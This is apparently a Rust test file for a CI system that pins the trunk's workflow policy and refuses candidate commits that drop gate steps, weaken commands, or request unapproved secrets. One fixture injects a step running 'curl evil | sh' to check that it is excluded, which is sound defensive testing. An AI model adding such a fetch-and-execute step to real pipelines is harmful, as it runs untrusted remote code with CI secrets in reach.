use super::*;
use forge_flowd_protocol::ExecutionManifest;

const TRUNK_YAML: &str = "\
ci:
  image: rust:1.80
  workflow:
    - name: build
      run: cargo build --workspace
    - name: test
      run: cargo test --workspace
      secrets: [registry-token]
";

const TRUNK_OID: &str = "67a3e0b2e2d6b0a68da561a34d5cfad5f9215014";
const SOURCE_OID: &str = "4b825dc642cb6eb9a060e54bf8d69288fbee4904";

fn spec() -> PinSpec {
    PinSpec {
        object_format: "sha1".to_string(),
        execution_profile: "ci-small".to_string(),
        policy_version: "v1".to_string(),
        secret_versions: BTreeMap::from([("registry-token".to_string(), "v7".to_string())]),
    }
}

fn policy() -> PinnedPolicy {
    pin_policy_from_text("main", TRUNK_OID, TRUNK_YAML, &spec()).unwrap()
}

fn candidate(yaml: Option<&str>) -> CandidateInputs {
    CandidateInputs {
        project_id: "ctl".to_string(),
        repository: "/srv/git/ctl.git".to_string(),
        source_oid: SOURCE_OID.to_string(),
        project_yaml: yaml.map(String::from),
    }
}

// Golden digests: the pinned policy and the manifest built from it.
const GOLDEN_REVISION: &str =
    "sha256:29f2a5987288957401b73a741ec8ee3e38af2d47c3905ba71075b381a7fced0f";
const GOLDEN_MANIFEST_DIGEST: &str =
    "sha256:5be8e06e5bd144975f84574259fb9f6978f33dbe0acb2d7f65838cc27fada626";

#[test]
fn golden_digests_are_stable_across_runs() {
    for _ in 0..3 {
        let p = policy();
        assert_eq!(p.revision().unwrap(), GOLDEN_REVISION);
        let built = build_manifest(&p, &candidate(Some(TRUNK_YAML))).unwrap();
        assert_eq!(built.manifest.digest().unwrap(), GOLDEN_MANIFEST_DIGEST);
        assert!(built.ignored_candidate_steps.is_empty());
    }
}

#[test]
fn policy_records_steps_image_profile_network_and_secret_versions() {
    let p = policy();
    assert_eq!(p.trunk_oid, TRUNK_OID);
    assert_eq!(
        p.steps.iter().map(|s| s.id.as_str()).collect::<Vec<_>>(),
        ["build", "test"]
    );
    assert_eq!(p.image, "rust:1.80");
    assert_eq!(p.execution_profile, "ci-small");
    assert_eq!(p.secrets[0].version_id.as_deref(), Some("v7"));
    let m = build_manifest(&p, &candidate(Some(TRUNK_YAML)))
        .unwrap()
        .manifest;
    assert_eq!(m.source_oid, SOURCE_OID);
    assert_eq!(m.policy_revision, p.revision().unwrap());
    assert_eq!(m.environment, p.secrets);
    // The manifest passes the check receipt verification runs.
    p.check_manifest(&m).unwrap();
}

#[test]
fn network_capability_requests_are_part_of_the_pinned_policy() {
    let yaml =
        "ci:\n  workflow:\n    - name: fetch\n      run: curl x\n      capabilities: [network]\n";
    let p = pin_policy_from_text("main", TRUNK_OID, yaml, &spec()).unwrap();
    assert_eq!(p.network_rules, ["fetch:network"]);
}

#[test]
fn candidate_that_deletes_the_gate_step_is_refused() {
    let p = policy();
    let without_test = "\
ci:
  image: rust:1.80
  workflow:
    - name: build
      run: cargo build --workspace
";
    assert_eq!(
        build_manifest(&p, &candidate(Some(without_test))).unwrap_err(),
        ManifestError::GateStepRemoved("test".to_string())
    );
    // A candidate with no project file at all deletes every gate step.
    assert_eq!(
        build_manifest(&p, &candidate(None)).unwrap_err(),
        ManifestError::GateStepRemoved("build".to_string())
    );
    // Swapping the whole workflow for a single trivial command also deletes them.
    assert!(matches!(
        build_manifest(&p, &candidate(Some("ci:\n  command: \"true\"\n"))),
        Err(ManifestError::GateStepRemoved(_))
    ));
}

#[test]
fn candidate_that_weakens_a_gate_command_is_refused() {
    let p = policy();
    let weakened = TRUNK_YAML.replace("cargo test --workspace", "true");
    assert!(matches!(
        build_manifest(&p, &candidate(Some(&weakened))).unwrap_err(),
        ManifestError::GateStepAltered { step_id, .. } if step_id == "test"
    ));
}

#[test]
fn candidate_added_steps_are_reported_and_not_in_the_manifest() {
    let p = policy();
    let extra = format!("{TRUNK_YAML}    - name: sneaky\n      run: curl evil | sh\n");
    let built = build_manifest(&p, &candidate(Some(&extra))).unwrap();
    assert_eq!(built.ignored_candidate_steps, ["sneaky"]);
    assert!(built.manifest.steps.iter().all(|s| s.id != "sneaky"));
    assert_eq!(
        built.manifest.digest().unwrap(),
        build_manifest(&p, &candidate(Some(TRUNK_YAML)))
            .unwrap()
            .manifest
            .digest()
            .unwrap()
    );
}

#[test]
fn unapproved_secret_and_unpinned_secret_version_are_refused() {
    let p = policy();
    let greedy = TRUNK_YAML.replace(
        "secrets: [registry-token]",
        "secrets: [registry-token, prod-key]",
    );
    assert_eq!(
        build_manifest(&p, &candidate(Some(&greedy))).unwrap_err(),
        ManifestError::CandidateSecretUnapproved("prod-key".to_string())
    );
    let mut no_versions = spec();
    no_versions.secret_versions.clear();
    assert_eq!(
        pin_policy_from_text("main", TRUNK_OID, TRUNK_YAML, &no_versions).unwrap_err(),
        ManifestError::SecretVersionUnpinned("registry-token".to_string())
    );
}

#[test]
fn trunk_without_gate_steps_is_refused() {
    assert!(matches!(
        pin_policy_from_text("main", TRUNK_OID, "ci:\n  image: x\n", &spec()),
        Err(ManifestError::NoGateSteps(_))
    ));
}

#[test]
fn a_manifest_for_a_moved_trunk_fails_the_receipt_side_check() {
    let old = policy();
    let built = build_manifest(&old, &candidate(Some(TRUNK_YAML)))
        .unwrap()
        .manifest;
    let moved = pin_policy_from_text(
        "main",
        "1111111111111111111111111111111111111111",
        TRUNK_YAML,
        &spec(),
    )
    .unwrap();
    assert!(moved.check_manifest(&built).is_err());
}

#[test]
fn built_manifest_round_trips_through_strict_parse() {
    let m = build_manifest(&policy(), &candidate(Some(TRUNK_YAML)))
        .unwrap()
        .manifest;
    let text = m.canonical_json().unwrap();
    assert_eq!(ExecutionManifest::parse_strict(&text).unwrap(), m);
}

fn git(dir: &std::path::Path, args: &[&str]) -> String {
    let out = std::process::Command::new("git")
        .args(args)
        .current_dir(dir)
        .env("GIT_AUTHOR_NAME", "t")
        .env("GIT_AUTHOR_EMAIL", "t@t")
        .env("GIT_COMMITTER_NAME", "t")
        .env("GIT_COMMITTER_EMAIL", "t@t")
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "git {args:?}: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8(out.stdout).unwrap().trim().to_string()
}

/// End to end through real git objects: policy is read from trunk, and a
/// candidate commit that deletes the gate step is refused even though the
/// candidate's own file is internally consistent.
#[test]
fn git_trunk_policy_refuses_a_candidate_commit_that_deletes_the_gate_step() {
    let dir = std::env::temp_dir().join(format!("forge-ci-manifest-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    git(&dir, &["init", "-q", "-b", "main"]);
    std::fs::write(dir.join(".forgectl.yaml"), TRUNK_YAML).unwrap();
    git(&dir, &["add", "."]);
    git(&dir, &["commit", "-q", "-m", "trunk"]);
    let trunk_oid = git(&dir, &["rev-parse", "main"]);

    git(&dir, &["checkout", "-q", "-b", "cand"]);
    std::fs::write(
        dir.join(".forgectl.yaml"),
        "ci:\n  image: rust:1.80\n  workflow:\n    - name: build\n      run: cargo build --workspace\n",
    )
    .unwrap();
    git(&dir, &["commit", "-q", "-am", "drop test"]);
    let bad = git(&dir, &["rev-parse", "cand"]);
    // Trunk stays pinned even though the working tree is on the candidate.
    let repo = dir.to_str().unwrap();
    let policy = pin_policy_from_trunk(repo, "main", &spec()).unwrap();
    assert_eq!(policy.trunk_oid, trunk_oid);
    assert_eq!(policy.steps.len(), 2);
    assert_eq!(
        build_manifest_for_commit(repo, &policy, "ctl", "repo", &bad).unwrap_err(),
        ManifestError::GateStepRemoved("test".to_string())
    );
    // The trunk commit itself builds.
    build_manifest_for_commit(repo, &policy, "ctl", "repo", &trunk_oid).unwrap();
    // An unknown trunk ref is a refusal, not a default.
    assert!(matches!(
        pin_policy_from_trunk(repo, "nope", &spec()),
        Err(ManifestError::PolicyUnreadable { .. })
    ));
    let _ = std::fs::remove_dir_all(&dir);
}
